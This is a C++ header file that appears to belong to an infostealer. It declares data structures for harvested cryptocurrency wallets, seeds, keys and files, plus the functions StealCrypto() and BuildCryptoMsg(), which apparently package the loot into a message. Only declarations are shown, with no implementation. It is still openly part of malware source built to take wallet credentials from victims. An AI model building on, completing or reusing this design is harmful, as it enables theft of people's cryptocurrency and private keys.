#pragma once
#include <string>
#include <vector>
#include <cstdint>

struct CryptoFile {
    std::string path;
    std::vector<uint8_t> data;
};

struct CryptoHit {
    std::string wallet;
    std::string source;
    std::string preview;
    CryptoFile file;
};

struct CryptoOut {
    std::string summary;
    std::vector<CryptoHit> hits;
    long nwallets = 0;
    long nseeds = 0;
    long nkeys = 0;
    long nfiles = 0;
};

CryptoOut StealCrypto();
std::string BuildCryptoMsg(const CryptoOut& c);
